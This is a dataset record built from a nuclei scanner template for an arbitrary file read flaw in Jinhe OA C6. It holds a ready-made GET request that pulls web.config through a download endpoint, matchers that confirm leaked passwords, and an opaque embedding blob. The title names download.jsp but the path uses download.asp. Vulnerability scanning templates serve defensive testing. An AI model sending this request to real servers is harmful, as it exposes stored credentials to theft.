# Slot: 8dcbaa1715b6abc3
## Domain
security/nuclei/high

## Invariant
Jinhe OA C6 download.jsp - Arbitary File Read

## Context
tags: jinhe, lfi, misconfig, vuln
cwe: CWE-22, CWE-73
provenance: nuclei-templates/http/vulnerabilities/jinhe/jinhe-oa-c6-lfi.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config']

## Gate
- dsl part=body values=['status_code == 200', 'contains(body,"<configuration>") && contains(body,"password=")', 'contains(header,"filename=") && contains(header,"application/octet-stream")'] cond=and

## Embedding
6/cC+xXs/fLr9w7kAxAQCPEL9vwP+BcN7xzz9fjV9/bxCgoG6fsI+gcQ6QsEAgoVBf8OEhMCDPsVDP0S/hPUEgvxAfb+//H78xgMCQ0UAfrvEgH1AvP6Ahn89/oaBwP9Afb/f+z8CAgD8uoFF/gI9yDhAvcQBvcZCvsZBAsAABgRHfAABgIDCxT4COcB8PPz+hXvEvjvBw/6AvoK/xL/BAH88xQB5gQDAPr1E/zyBAL/+QgO7vjuFwD57/jz/+fmA/r58QL78+wnJvIT6f/86v/1+RH+EeP5DgcQ9ffw64L77/QD8wMGCwcaFtvwCfcH/OUd+Pfq/wEGHRES5BETCegU/vENDv3+CgjgDAX0Bgv1/xIFHQ757gb/AgYSBu0I9Pj/DPvyEe/9AAT36O8ABwoF9PMV9PoX/P/3DO4XAJoGGRjl+xfg9hH2CersDQQPBg8BCQU1APEMCBgFAAQHDP/xBfkQ/vQCCOj4Bfn58Qz8/QEFBv8aEeX+/RPtEwfo

## Metadata
- source: marked
- severity: high
